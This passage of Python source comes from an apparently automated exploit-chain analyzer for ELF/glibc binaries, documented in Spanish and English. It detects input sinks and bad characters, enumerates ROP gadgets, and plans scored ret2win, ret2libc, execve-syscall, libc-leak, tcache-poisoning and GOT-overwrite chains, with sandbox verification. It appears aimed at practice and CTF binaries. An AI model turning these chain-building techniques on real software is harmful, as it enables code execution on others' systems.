    # aplicabilidad del driver UAF por reutilizacion de chunk (puntero a funcion en offset 0,
    # sin envenenar tcache): reutiliza el chequeo barato de autouaf.py (simbolos win + malloc +
    # free). Tecnica distinta de heap_shell_ok (esa necesita un doble-free real y fabricar un
    # chunk falso en free@GOT; esta solo necesita que el siguiente malloc del mismo tamano
    # recicle el chunk liberado).
    try:
        from .autouaf import _uaf_applicable
        f["uaf_fnptr_ok"] = _uaf_applicable(binary)
    except Exception:
        pass
    # aplicabilidad del driver tcache dup (double-free + UAF write -> GOT alineada a 16
    # bytes = system(), sin __free_hook/__malloc_hook para glibc >= 2.34): reutiliza el
    # chequeo barato de autotcachedup.py (malloc + free, sin win() -- si hay win(), las
    # tecnicas mas directas heap_shell_ok/uaf_fnptr_ok ya cubren el caso).
    try:
        from .autotcachedup import _tcache_dup_applicable
        f["tcache_dup_ok"] = _tcache_dup_applicable(binary)
    except Exception:
        pass
    # aplicabilidad de las familias de heap con verificador dedicado (hof/hos/hoe/botcake/largebin/
    # stash): todas son de forma de practica (ASLR off, simbolos fijos), asi que el pre-chequeo es la
    # presencia de la forma de simbolos que su driver necesita. El symbol-set se lee una sola vez.
    try:
        _syms = _elf_symbol_names(binary)
        if _syms is not None:
            _win = "win" in _syms
            _handler = any(s in _syms for s in ("handler", "fnptr", "hook"))
            f["hof_ok"] = _win and "heap" in _syms and _handler
            f["hos_ok"] = _win and _handler                 # house-of-spirit: real tcache, no heap sym
            f["hoe_ok"] = _win and "heap" in _syms and _handler
            f["botcake_ok"] = _win and "chunks" in _syms and any(s in _syms for s in ("handler", "fnptr"))
            f["largebin_ok"] = _win and "heap" in _syms and any(s in _syms for s in ("slot", "target", "fnptr"))
            f["stash_ok"] = _win and any(s in _syms for s in ("hobj", "fake", "fnptr"))
            f["hoc_ok"] = _win and "global_max_fast" in _syms and "fastbinsY" in _syms
            f["unlink_ok"] = _win and "chunkptr" in _syms and _handler
            f["fastdup_ok"] = _win and "fasttop" in _syms and any(s in _syms for s in ("hslot", "fake"))
            f["homind_ok"] = _win and "hom_slot" in _syms and "heap" in _syms
            f["fsop_ok"] = _win and "fake_vtable" in _syms and ("fp" in _syms or "file" in _syms)
    except Exception:
        pass
    return f


def _elf_symbol_names(binary: str):
    """The set of ELF symbol names (symtab + dynsym), or None if pyelftools is unavailable. Used to
    cheaply decide which practice-shaped heap families apply before paying for a sandbox run."""
    try:
        from elftools.elf.elffile import ELFFile
    except Exception:
        return None
    try:
        names = set()
        with open(binary, "rb") as fh:
            elf = ELFFile(fh)
            for sec in elf.iter_sections():
                if sec.name in (".symtab", ".dynsym"):
                    for s in sec.iter_symbols():
                        if s.name:
                            names.add(s.name)
        return names
    except Exception:
        return None


# bytes prohibidos por sink de entrada (el terminador del sink corta el payload ahi)
_SINK_BADCHARS = {
    "gets": {0x0a}, "fgets": {0x0a}, "gets_s": {0x0a},
    "scanf": {0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20}, "isoc99_scanf": {0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20},
    "strcpy": {0x00}, "strncpy": {0x00}, "strcat": {0x00}, "sprintf": {0x00}, "stpcpy": {0x00},
    "read": set(), "fread": set(), "recv": set(), "recvfrom": set(),   # binario-safe
}
# prioridad para elegir el sink que gobierna los bad-chars (el mas restrictivo relevante)
_SINK_ORDER = ("scanf", "isoc99_scanf", "gets", "fgets", "gets_s", "strcpy", "strncpy", "strcat",
               "sprintf", "stpcpy", "read", "fread", "recv", "recvfrom")


def _overflow_sink(binary: str):
    """Sink de entrada de la funcion vulnerable (el que gobierna los bad-chars). Devuelve el nombre
    o None. Busca la funcion que llama a un sink de lectura y toma el mas restrictivo presente.

    Bug real encontrado en vivo (mismo patron que _sink_callsites en reachability.py, y el mismo
    ya mitigado en el bucle equivalente de _overflow_sink mas abajo con cap de 400/20s): este
    bucle recorria TODAS las funciones de `aflj` (cientos/miles en un binario estatico) llamando
    a `r.cmd(f"pdf @ {nm}")` SIN NINGUN limite -- ni de cantidad, ni de tiempo, ni de timeout por
    llamada individual. Ahora aplica el mismo cap (400 funciones / 20s) y pasa cada comando por
    r2session.cmd_timeout en vez del `r.cmd()` crudo."""
    try:
        import json
        import re as _re
        import time as _time
        from ..oracles.r2session import cmd_timeout as _r2cmd, get as _r2get
        if _r2get(binary) is None:
            return None
        present = set()
        _t0 = _time.time()
        for _i, fn in enumerate(json.loads(_r2cmd(binary, "aflj", 30.0) or "[]")):
            if _i >= 400 or (_time.time() - _t0) > 20.0:
                break
            nm = fn.get("name", "")
            dis = _r2cmd(binary, f"pdf @ {nm}", 15.0) or ""
            for s in _SINK_ORDER:
                # \b (limite de palabra) en vez de substring: sin el, "gets" hacia match dentro de
                # "sym.imp.getsockopt"/"call getsockopt" -- confirmado con un binario real que solo
                # llama a getsockopt(), donde se fabricaban badchars de gets() (0x0a prohibido) que
                # no aplican, degradando o rompiendo candidatos de cadena validos.
                if _re.search(rf"\b{_re.escape(s)}\b", dis):
                    present.add(s)
        for s in _SINK_ORDER:            # el primero por prioridad manda
            if s in present:
                return s
    except Exception:
        return None
    return None


def _sig_bytes(addr):
    """Bytes significativos (little-endian, sin ceros altos de relleno) de una direccion."""
    if not isinstance(addr, int) or addr <= 0:
        return []
    out = []
    v = addr
    while v > 0:
        out.append(v & 0xff)
        v >>= 8
    return out


def _bad_in(addr, badset):
    return sorted({b for b in _sig_bytes(addr) if b in badset})


def _apply_badchars(chain: "ExploitChain", addrs, badset, sink: str, lang: str) -> None:
    """Marca break-points si alguna direccion de la cadena contiene un byte prohibido por el sink."""
    if not badset:
        return
    es = lang == "es"
    for a in addrs:
        bad = _bad_in(a, badset)
        if bad:
            bstr = ", ".join(hex(b) for b in bad)
            chain.break_points.append(
                (f"La direccion {hex(a)} contiene byte(s) prohibido(s) {bstr}: el sink de entrada "
                 f"`{sink}` corta el payload ahi, asi que esa direccion no se puede escribir tal cual "
                 "(hace falta stack pivot, otra gadget/direccion, o partial overwrite)." if es else
                 f"Address {hex(a)} contains forbidden byte(s) {bstr}: the input sink `{sink}` "
                 "truncates the payload there, so that address cannot be written as-is (needs a "
                 "stack pivot, a different gadget/address, or a partial overwrite)."))


def _score(chain: ExploitChain) -> None:
    """Puntuacion TECNICA (0-100) por propiedades objetivas. No es recomendacion de ataque."""
    unmet = sum(1 for r in chain.requirements if r.startswith("[X]"))
    chain.unmet_requirements = unmet
    blockers = len(chain.break_points)
    ng = len(chain.gadgets_used)
    conflicts = sum(1 for c in chain.constraints if "conflicto" in c.lower() or "conflict" in c.lower())
    s = 100 - 8 * ng - 25 * unmet - 12 * blockers - 6 * conflicts
    chain.score = max(0, min(100, s))
    chain.score_detail = {"gadgets": ng, "requisitos_incumplidos": unmet,
                          "puntos_de_rotura": blockers, "conflictos_clobber": conflicts}
    chain.feasible = (unmet == 0 and blockers == 0)


def _should_attempt_verify(c: ExploitChain, f: dict, allow_canary: bool = False) -> bool:
    """Decide si merece la pena INTENTAR la verificacion real en sandbox (no solo si la cadena es
    'feasible' en el sentido estatico/teorico). BUG que arregla: `c.feasible` tambien exige CERO
    break_points, y _mitig_breakpoints() anade un break_point de PIE ('direcciones aleatorias, la
    cadena se rompe sin fuga') a CUALQUIER cadena de direccion fija en un binario PIE -- pero los
    verificadores de autopie.py (autopie_ret2win/autopie_rop) EXISTEN precisamente para ese caso:
    resuelven la base real en el sandbox (ASLR off) sin necesitar ninguna fuga. Con el gate
    anterior (`c.feasible`), esos verificadores YA FUNCIONABAN si se llamaban directamente, pero
    `analyze_chains()` nunca los intentaba en NINGUN binario PIE -- confirmado con ret2win_pie:
    autopie_ret2win() por si solo verifica en ~unos segundos, pero la cadena salia
    'feasible=False' por el break_point de PIE y _verify_chain() nunca se invocaba.
    El canary bloquea el intento para CUALQUIER cadena de overflow lineal (ret2win, ret2libc, ...):
    ninguno de sus drivers rompe el canary, asi que intentarlo solo gastaria sandbox en un fallo
    casi seguro. La UNICA excepcion es la cadena 'canary bypass' (allow_canary=True), cuyo driver
    (autocanary) EXISTE precisamente para eso: filtra el canary via %s y reescribe su valor, por lo
    que un canary activo es su precondicion, no un bloqueo."""
    if c.unmet_requirements != 0:
        return False
    if f.get("canary") is True and not allow_canary:
        return False
    return True


def _req(met: bool, es: str, en: str, lang: str) -> str:
    """Linea de requisito con marcador NEUTRO de idioma ([OK]/[X]) para el scoring + texto bilingue."""
    return ("[OK] " if met else "[X] ") + (es if lang == "es" else en)


def _mitig_breakpoints(f: dict, uses_fixed_addr: bool, lang: str) -> tuple[List[str], List[str]]:
    """Mitigaciones relevantes y puntos de rotura que introducen para una cadena de overflow."""
    es = lang == "es"
    mit, brk = [], []
    if f.get("canary") is True:
        mit.append("Stack canary ACTIVO" if es else "Stack canary ON")
        brk.append("Canary activo: el overflow lineal se detecta antes de retornar; la cadena se "
                   "rompe salvo que exista una fuga del canary." if es else
                   "Canary on: a linear overflow is detected before return; the chain breaks unless a "
                   "canary leak exists.")
    if f.get("pie") is True and uses_fixed_addr:
        mit.append("PIE ACTIVO" if es else "PIE ON")
        brk.append("PIE activo: las direcciones (win/gadgets/system/'/bin/sh') son aleatorias; la "
                   "cadena se rompe sin una fuga de direccion (leak)." if es else
                   "PIE on: addresses (win/gadgets/system/'/bin/sh') are randomized; the chain breaks "
                   "without an address leak.")
    if f.get("nx") is True:
        mit.append("NX ACTIVO (no shellcode; la via es ROP)" if es else "NX ON (no shellcode; ROP is the path)")
    return mit, brk


def analyze_chains(binary: str, reg=None, verify: bool = False, lang: str = "es") -> ChainAnalysis:
    es = lang == "es"
    L = (lambda a, b: a) if es else (lambda a, b: b)
    f = _facts(binary, reg)
    # Todas las cadenas de este modulo son ELF/glibc/Linux x86: GOT/PLT, tcache, execve,
    # '/bin/sh'... nada de eso existe en un PE (Windows) o Mach-O (macOS). Antes se generaban
    # (y con verify=True, se intentaban VERIFICAR EN SANDBOX) igualmente para esos binarios,
    # mostrando en el informe una cadena "tcache dup -> free@GOT=system()" o un script pwntools
    # con 'context.update(os=linux)' para un .exe de Windows -- ademas de ser enganoso, cada
    # intento de verificacion es una tanda de docker que nunca puede tener exito, desperdiciada.
    # Confirmado con un PE real (Ingrid.exe, x86 32-bit, os=windows): bintype='pe' en `ij`.
    if f.get("bintype") not in (None, "elf"):
        note = L("Analizador de cadenas no aplicable: el binario es "
                 f"{f.get('bintype')} ({f.get('arch','?')}), no ELF/Linux. Las tecnicas de esta "
                 "seccion (GOT/PLT, tcache, execve, cadenas '/bin/sh') son especificas de glibc "
                 "y no tienen equivalente aqui.",
                 f"Chain analyzer not applicable: the binary is {f.get('bintype')} "
                 f"({f.get('arch','?')}), not ELF/Linux. This section's techniques "
                 "(GOT/PLT, tcache, execve, '/bin/sh' strings) are glibc-specific and have no "
                 "equivalent here.")
        return ChainAnalysis(arch=f["arch"], applicable=False, note=note)
    _bits = 32 if _is32(f.get("arch")) else 64
    gadgets = _enum_gadgets(binary, bits=_bits)
    _arsenal = _full_arsenal(binary, gadgets, f)
    an = ChainAnalysis(arch=f["arch"], gadgets=gadgets, arsenal=_arsenal)
    # bad-chars gobernados por el sink de entrada (no-PIE: direcciones fijas comprobables)
    _sink = _overflow_sink(binary)
    _badset = _SINK_BADCHARS.get(_sink, set()) if (_sink and f.get("pie") is not True) else set()

    # --- primitivas y control (tecnico) ---
    rip = f.get("rip_offset") is not None or f.get("win") is not None
    reg_control = sorted({r for g in gadgets for r in g.sets})
    # mejor gadget por registro controlable (direccion + stack delta) para el detalle tecnico
    reg_gadgets = {}
    for rc in reg_control:
        g = _best_for(gadgets, rc)
        if g:
            reg_gadgets[rc] = {"addr": hex(g.addr), "delta": g.stack_delta, "text": g.text}
    pivot_g = next((g for g in gadgets if g.kind == "pivot"), None)
    pivot = pivot_g is not None
    _off = f.get("rip_offset")
    bits = 64 if "64" in an.arch else 32
    wsz = bits // 8
    if rip:
        if _off is not None:
            an.primitives.append(L(
                f"Control de RIP por desbordamiento lineal de pila: offset {_off} B hasta la direccion "
                f"de retorno guardada (buffer local + RBP salvado de {wsz} B); el qword en [RSP] tras el "
                f"epilogo `leave; ret` se sobrescribe con el destino. SysV AMD64, alineacion {wsz} B.",
                f"RIP control via linear stack overflow: {_off} B offset to the saved return address "
                f"(local buffer + saved RBP {wsz} B); the qword at [RSP] after the `leave; ret` epilogue "
                f"is overwritten with the target. SysV AMD64, {wsz} B alignment."))
        else:
            an.primitives.append(L("Control de RIP por desbordamiento de pila (offset por determinar)",
                                   "RIP control via stack overflow (offset to be determined)"))
    if reg_gadgets:
        det = ", ".join(f"{r.upper()} @ {reg_gadgets[r]['addr']} (delta {reg_gadgets[r]['delta']} B)"
                        for r in reg_control if r in reg_gadgets)
        an.primitives.append(L(
            "Control de registros (convencion SysV AMD64: 1os args en RDI, RSI, RDX, RCX, R8, R9) "
            "via gadgets `pop reg; ret`: " + det,
            "Register control (SysV AMD64 convention: first args in RDI, RSI, RDX, RCX, R8, R9) via "
            "`pop reg; ret` gadgets: " + det))
    if pivot_g:
        an.primitives.append(L(
            f"Pivote de RSP disponible: `{pivot_g.text}` @ {hex(pivot_g.addr)} (redirige el marco de "
            "pila hacia datos controlados, util con overflow corto).",
            f"RSP pivot available: `{pivot_g.text}` @ {hex(pivot_g.addr)} (redirects the stack frame to "
            "controlled data, useful with a short overflow)."))
    an.control = {"RIP": rip, "RSP_pivot": pivot, "regs": reg_control,
                  "rip_offset": _off, "arch_bits": bits, "word": wsz,
                  "reg_gadgets": reg_gadgets,
                  "pivot_gadget": (hex(pivot_g.addr) if pivot_g else None)}
    an.target = ("execve('/bin/sh')" if (f.get("system") or f.get("binsh")) else
                 ("win()" if f.get("win") is not None else L("control de flujo", "control flow")))

    ovf = L("Desbordamiento de pila", "Stack overflow")
    ripc = L("Control de RIP", "RIP control")
    chains: List[ExploitChain] = []

    # 1) ret2win: overflow -> win()
    c = ExploitChain(name="ret2win", target="win()")
    has_win = f.get("win") is not None
    c.requirements = [
        _req(rip, "control de RIP (offset de retorno)", "RIP control (return offset)", lang),
        _req(has_win, "funcion objetivo win()/giveshell en el binario",
             "target function win()/giveshell in the binary", lang)]
    c.regs_needed = []
    c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
    winaddr = f.get("win") or 0
    c.steps = [
        ChainStep("vuln", ovf, L("Entrada sin acotar sobre buffer local", "Unbounded input into a local buffer"),
                  stack=L("se sobrescribe hasta la direccion de retorno guardada",
                          "overwrites up to the saved return address")),
        ChainStep("primitive", ripc,
                  (f"offset={f.get('rip_offset')}" if f.get("rip_offset") is not None
                   else L("offset por determinar", "offset to be determined")),
                  regs={"rip": L("controlado", "controlled")},
                  stack=L("RIP = siguiente qword tras el offset", "RIP = next qword after the offset")),
        ChainStep("target", "win()",
                  (L(f"salta a win() en {hex(winaddr)}", f"jumps to win() at {hex(winaddr)}") if has_win
                   else L("requiere win()", "requires win()")),
                  addr=winaddr or None, regs={"rip": hex(winaddr) if has_win else "?"},
                  constraints=L("alinear el stack (16B) con un gadget `ret` si win() llama a system",
                                "align the stack (16B) with a `ret` gadget if win() calls system"))]
    _apply_badchars(c, [f.get("win")] if f.get("win") else [], _badset, _sink, lang)
    _score(c)
    if verify and _should_attempt_verify(c, f):
        c.sim_result, c.verified, c.proof = _verify_chain(binary, "ret2win", f, lang)
    chains.append(c)

    # 2) ret2libc -> system('/bin/sh').
    #    64b: pop rdi=&/bin/sh (SysV: 1er arg en RDI); ret -> system.
    #    32b (cdecl): los argumentos van en la PILA, NO en registros -> no hace falta `pop`;
    #        se coloca [system][retorno_falso][&/bin/sh] directamente tras la direccion de retorno.
    has_sys, has_binsh = f.get("system") is not None, f.get("binsh") is not None
    if _bits == 32:
        c = ExploitChain(name="ret2libc system", target="system('/bin/sh')")
        c.requirements = [
            _req(rip, "control de RIP", "RIP control", lang),
            _req(has_sys, "system() en PLT/simbolos", "system() in PLT/symbols", lang),
            _req(has_binsh, "cadena '/bin/sh' en el binario", "'/bin/sh' string in the binary", lang)]
        c.regs_needed = []     # cdecl: argumentos en la pila, sin gadgets de registro
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.constraints.append(L(
            "cdecl x86-32: el argumento va en la pila tras una direccion de retorno de 4B "
            "(usa `exit` o un gadget `ret` como retorno falso para salir limpio)",
            "x86-32 cdecl: the argument sits on the stack after a 4B return address "
            "(use `exit` or a `ret` gadget as the fake return for a clean exit)"))
        c.steps = [
            ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
            ChainStep("primitive", ripc, regs={"eip": L("controlado", "controlled")}),
            ChainStep("gadget", "layout de pila (cdecl)",
                      L("[system][ret_falso][&'/bin/sh'] colocados tras EIP",
                        "[system][fake_ret][&'/bin/sh'] placed after EIP"),
                      stack=L("arg1 = &'/bin/sh' en [esp+4] al entrar en system",
                              "arg1 = &'/bin/sh' at [esp+4] on entry to system")),
            ChainStep("target", "system('/bin/sh')",
                      (L(f"system en {hex(f['system'])}", f"system at {hex(f['system'])}") if has_sys
                       else L("requiere system()", "requires system()")),
                      addr=f.get("system"))]
        _apply_badchars(c, [a for a in [f.get("system"), f.get("binsh")] if a], _badset, _sink, lang)
    else:
        c = ExploitChain(name="ret2libc system", target="system('/bin/sh')")
        g_rdi = _best_for(gadgets, "rdi")
        c.requirements = [
            _req(rip, "control de RIP", "RIP control", lang),
            _req(bool(g_rdi), "gadget `pop rdi; ret` (1er argumento)", "gadget `pop rdi; ret` (1st argument)", lang),
            _req(has_sys, "system() en PLT/simbolos", "system() in PLT/symbols", lang),
            _req(has_binsh, "cadena '/bin/sh' en el binario", "'/bin/sh' string in the binary", lang)]
        c.regs_needed = ["rdi"]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        if g_rdi:
            c.gadgets_used = [g_rdi.addr]
            if g_rdi.clobbers:
                c.constraints.append(L("posible conflicto de clobber: ", "possible clobber conflict: ")
                                     + ", ".join(g_rdi.clobbers))
            if g_rdi.side_effects:
                c.constraints.append(L("efecto secundario del gadget rdi: ", "rdi gadget side effect: ")
                                     + g_rdi.side_effects)
        c.steps = [
            ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
            ChainStep("primitive", ripc, regs={"rip": L("controlado", "controlled")}),
            ChainStep("gadget", "pop rdi; ret", g_rdi.text if g_rdi else L("AUSENTE", "ABSENT"),
                      addr=g_rdi.addr if g_rdi else None, regs={"rdi": "&'/bin/sh'"},
                      stack=f"delta={g_rdi.stack_delta}B" if g_rdi else "",
                      constraints=((g_rdi.side_effects or L("sin efectos secundarios", "no side effects")) if g_rdi
                                   else L("gadget ausente", "gadget absent"))),
            ChainStep("target", "system('/bin/sh')",
                      (L(f"system en {hex(f['system'])}", f"system at {hex(f['system'])}") if has_sys
                       else L("requiere system()", "requires system()")),
                      addr=f.get("system"), regs={"rdi": "&'/bin/sh'"})]
        _apply_badchars(c, [a for a in [g_rdi.addr if g_rdi else None, f.get("system"), f.get("binsh")] if a],
                        _badset, _sink, lang)
    _score(c)
    if verify and _should_attempt_verify(c, f):
        c.sim_result, c.verified, c.proof = _verify_chain(binary, "ret2libc", f, lang)
    chains.append(c)

    # 3) execve por syscall. 64b: pop rax=59; pop rdi=&/bin/sh; pop rsi=0; pop rdx=0; syscall.
    #    32b: pop eax=11; pop ebx=&/bin/sh; pop ecx=0; pop edx=0; int 0x80.
    _a3 = _arg_regs(_bits)[:3]              # (rdi,rsi,rdx) o (ebx,ecx,edx)
    _accr = _acc(_bits)                     # rax o eax
    _syscall_insn = "int 0x80" if _bits == 32 else "syscall"
    _execve_num = _SYS_EXECVE_32 if _bits == 32 else _SYS_EXECVE
    _order = [_accr] + _a3                  # el acumulador (numero) + los 3 args
    c = ExploitChain(name="execve syscall", target="execve('/bin/sh',0,0)")
    need = {rn: _best_for(gadgets, rn) for rn in _order}
    g_sys = next((g for g in gadgets if g.kind == "syscall"), None)
    has_binsh = f.get("binsh") is not None
    c.requirements = [_req(rip, "control de RIP", "RIP control", lang)]
    for rname in _order:
        c.requirements.append(_req(bool(need[rname]), f"gadget `pop {rname}; ret`", f"gadget `pop {rname}; ret`", lang))
    c.requirements.append(_req(bool(g_sys), f"gadget `{_syscall_insn}`", f"gadget `{_syscall_insn}`", lang))
    c.requirements.append(_req(has_binsh, "cadena '/bin/sh' (o escribible en .bss)",
                               "'/bin/sh' string (or writable in .bss)", lang))
    c.regs_needed = list(_order)
    c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
    c.gadgets_used = [g.addr for g in list(need.values()) + [g_sys] if g]
    # RAZONAMIENTO arsenal -> cadena: conecta lo detectado en el arsenal (ret2csu, one_gadget) con
    # los huecos de esta cadena execve-por-syscall (pops de los 2 ultimos args que falten).
    _missing_args = [r for r in _a3[1:] if not need[r]]
    for note_es, note_en in _execve_arsenal_notes(_missing_args, _arsenal):
        c.constraints.append(L(note_es, note_en))
    for rname, g in need.items():
        if g and g.clobbers:
            other = [x for x in g.clobbers if x in c.regs_needed and x != rname]
            if other:
                c.constraints.append(L(f"conflicto de clobber en pop {rname}: destruye {', '.join(other)}",
                                       f"clobber conflict in pop {rname}: destroys {', '.join(other)}"))
    c.steps = [ChainStep("vuln", ovf),
               ChainStep("primitive", ripc, regs={"rip": L("controlado", "controlled")})]
    vals = {_accr: f"{_execve_num} (execve)", _a3[0]: "&'/bin/sh'", _a3[1]: "0", _a3[2]: "0"}
    setregs: dict = {}
    for rname in _order:
        g = need[rname]
        setregs = dict(setregs); setregs[rname] = vals[rname]
        c.steps.append(ChainStep("gadget", f"pop {rname}; ret", g.text if g else L("AUSENTE", "ABSENT"),
                                 addr=g.addr if g else None, regs=dict(setregs),
                                 stack=f"delta={g.stack_delta}B" if g else "",
                                 constraints=((g.side_effects or L("limpio", "clean")) if g
                                              else L("gadget ausente", "gadget absent"))))
    c.steps.append(ChainStep("target", f"{_syscall_insn} -> execve", g_sys.text if g_sys else L("syscall AUSENTE", "syscall ABSENT"),
                             addr=g_sys.addr if g_sys else None, regs=dict(setregs)))
    _apply_badchars(c, [g.addr for g in list(need.values()) + [g_sys] if g]
                    + ([f["binsh"]] if f.get("binsh") else []), _badset, _sink, lang)
    _score(c)
    if verify and _should_attempt_verify(c, f):
        c.sim_result, c.verified, c.proof = _verify_chain(binary, "execve", f, lang)
    chains.append(c)

    # 4) ret2libc + leak (2 ETAPAS): binario dinamico con NX, sin win ni system estatico. Fase 1
    #    filtra una direccion de libc (puts@GOT via puts@PLT) y reentra; fase 2 usa la base de libc
    #    para llamar system('/bin/sh'). Solo tiene sentido si NO hay una via mas simple (win/system).
    if f.get("puts") and f.get("system") is None and f.get("win") is None:
        c = ExploitChain(name="ret2libc + leak", target="system('/bin/sh') via libc")
        lk = f.get("leak_fn") or "puts"
        if _bits == 32:
            # x86-32 cdecl: el leak es `puts@plt; reentry; puts@GOT` (arg en la pila, sin `pop`).
            c.requirements = [
                _req(rip, "control de RIP", "RIP control", lang),
                _req(f.get("puts"), f"`{lk}` en PLT/GOT (para filtrar libc)", f"`{lk}` in PLT/GOT (to leak libc)", lang),
                _req(f.get("reenter"), "punto de reentrada (main/vuln) para la 2a etapa",
                     "reentry point (main/vuln) for stage 2", lang),
                _req(True, "libc del objetivo (offsets de system y '/bin/sh')",
                     "target libc (system and '/bin/sh' offsets)", lang)]
            c.regs_needed = []
            c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)
            c.constraints.append(L(
                "cdecl x86-32: argumentos en la pila; el leak es [{0}@plt][reentry][{0}@GOT] y la "
                "2a etapa [system][exit][&'/bin/sh'] -- sin gadgets `pop`".format(lk),
                "x86-32 cdecl: stack args; the leak is [{0}@plt][reentry][{0}@GOT] and stage 2 is "
                "[system][exit][&'/bin/sh'] -- no `pop` gadgets".format(lk)))
            c.steps = [
                ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
                ChainStep("primitive", ripc, regs={"eip": L("controlado", "controlled")}),
                ChainStep("gadget", f"[fase 1] {lk}@PLT( {lk}@GOT )",
                          L(f"filtra {lk}@GOT (en la pila) para calcular la base de libc y reentra",
                            f"leaks {lk}@GOT (on the stack) to compute the libc base and reenters"),
                          stack=L("[{0}@plt][reentry][{0}@GOT]".format(lk), "[{0}@plt][reentry][{0}@GOT]".format(lk)),
                          constraints=L("necesita la libc exacta para los offsets", "needs the exact libc for offsets")),
                ChainStep("gadget", "[fase 2] system (cdecl)",
                          L("con la base de libc: [system][exit][&'/bin/sh'] en la pila",
                            "with libc base: [system][exit][&'/bin/sh'] on the stack"),
                          stack="[system][exit][&'/bin/sh']"),
                ChainStep("target", "system('/bin/sh')",
                          L("shell via libc rebaseada", "shell via rebased libc"),
                          regs={"eip": "system@libc"})]
        else:
            g_rdi = _best_for(gadgets, "rdi")
            c.requirements = [
                _req(rip, "control de RIP", "RIP control", lang),
                _req(bool(g_rdi), "gadget `pop rdi; ret`", "gadget `pop rdi; ret`", lang),
                _req(f.get("puts"), f"`{lk}` en PLT/GOT (para filtrar libc)", f"`{lk}` in PLT/GOT (to leak libc)", lang),
                _req(f.get("reenter"), "punto de reentrada (main/vuln) para la 2a etapa",
                     "reentry point (main/vuln) for stage 2", lang),
                _req(True, "libc del objetivo (offsets de system y '/bin/sh')",
                     "target libc (system and '/bin/sh' offsets)", lang)]
            c.regs_needed = ["rdi"]
            c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)  # direcciones de libc en runtime
            if g_rdi:
                c.gadgets_used = [g_rdi.addr]
            c.steps = [
                ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
                ChainStep("primitive", ripc, regs={"rip": L("controlado", "controlled")}),
                ChainStep("gadget", f"[fase 1] pop rdi; {lk}@PLT",
                          L(f"filtra {lk}@GOT para calcular la base de libc y reentra en main",
                            f"leaks {lk}@GOT to compute the libc base and reenters main"),
                          addr=g_rdi.addr if g_rdi else None,
                          regs={"rdi": f"{lk}@GOT"}, stack=L("reentra: 2a etapa", "reenter: stage 2"),
                          constraints=L("necesita la libc exacta para los offsets", "needs the exact libc for offsets")),
                ChainStep("gadget", "[fase 2] pop rdi; system",
                          L("con la base de libc: rdi=&'/bin/sh', llama a system", "with libc base: rdi=&'/bin/sh', call system"),
                          regs={"rdi": "&'/bin/sh' (libc)"} ),
                ChainStep("target", "system('/bin/sh')",
                          L("shell via libc rebaseada", "shell via rebased libc"),
                          regs={"rip": "system@libc"})]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "ret2libc_leak", f, lang)
        chains.append(c)

    # 5) heap UAF -> tcache poison -> free@GOT=win(): binario menu-driven (new/free/edit/show) con
    # una funcion gift y free@GOT escribible. Antes de este bloque, autoheap_shell() (el driver que
    # de verdad hace el poisoning) EXISTIA y FUNCIONABA de forma standalone, pero nunca se llamaba
    # desde aqui -- classify_binary() marcaba estos binarios como 'uaf' correctamente, pero
    # analyze_chains() nunca intentaba verificarlos: se quedaban en 'plantilla, no verificada' para
    # siempre. Confirmado end-to-end: heapexp (que cumple heap_shell_ok) verifica con exito.
    if f.get("heap_shell_ok"):
        c = ExploitChain(name="uaf tcache-poison", target="win() via free@GOT overwrite")
        c.requirements = [
            _req(f.get("win") is not None, "funcion objetivo win()/giveshell en el binario",
                 "target function win()/giveshell in the binary", lang),
            _req(True, "simbolos win + free (heap menu-driven: new/free/edit/show)",
                 "win + free symbols (menu-driven heap: new/free/edit/show)", lang),
            _req(f.get("pie") is not True, "free@GOT en direccion fija (no-PIE)",
                 "free@GOT at a fixed address (non-PIE)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.steps = [
            ChainStep("vuln", L("Use-after-free / doble free", "Use-after-free / double free"),
                      L("el menu permite reusar un chunk liberado (new/free/edit/show)",
                        "the menu allows reusing a freed chunk (new/free/edit/show)")),
            ChainStep("primitive", L("Fuga de la clave de safe-linking", "Safe-linking key leak"),
                      L("free(0) en bin vacio -> fd=mangle(NULL)=(&chunk>>12); show(0) filtra la clave",
                        "free(0) into an empty bin -> fd=mangle(NULL)=(&chunk>>12); show(0) leaks the key")),
            ChainStep("gadget", "tcache poison",
                      L("free(1); free(0); edit(0, key^free_got): fd del chunk 0 = mangle(free@GOT)",
                        "free(1); free(0); edit(0, key^free_got): chunk 0's fd = mangle(free@GOT)"),
                      constraints=L("necesita reparar el vecino de free@GOT+8 (zeroed por tcache key-clear)",
                                    "needs repairing free@GOT+8's neighbor (zeroed by tcache key-clear)")),
            ChainStep("target", "free@GOT = win()",
                      L("malloc devuelve free@GOT; se escribe win() ahi; el siguiente free() lo dispara",
                        "malloc returns free@GOT; win() is written there; the next free() triggers it"),
                      addr=f.get("win"), regs={"rip": hex(f["win"]) if f.get("win") else "?"})]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "uaf_tcache", f, lang)
        chains.append(c)

    # 6) write-what-where (indice sin comprobar sobre un array global) -> GOT=win(): el binario
    # lee un indice y un valor (scanf) y escribe sin limites en un array global; sin PIE, el
    # offset entre el array y una entrada GOT (puts/printf/...) es ESTATICO -- no hace falta fuga.
    if f.get("wow_ok"):
        c = ExploitChain(name="write-what-where", target="win() via GOT overwrite")
        c.requirements = [
            _req(f.get("win") is not None, "funcion objetivo win()/giveshell en el binario",
                 "target function win()/giveshell in the binary", lang),
            _req(True, "simbolos win + table (indice/valor sin comprobar sobre un array global)",
                 "win + table symbols (unchecked index/value into a global array)", lang),
            _req(f.get("pie") is not True, "GOT en direccion fija (no-PIE)",
                 "GOT at a fixed address (non-PIE)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.steps = [
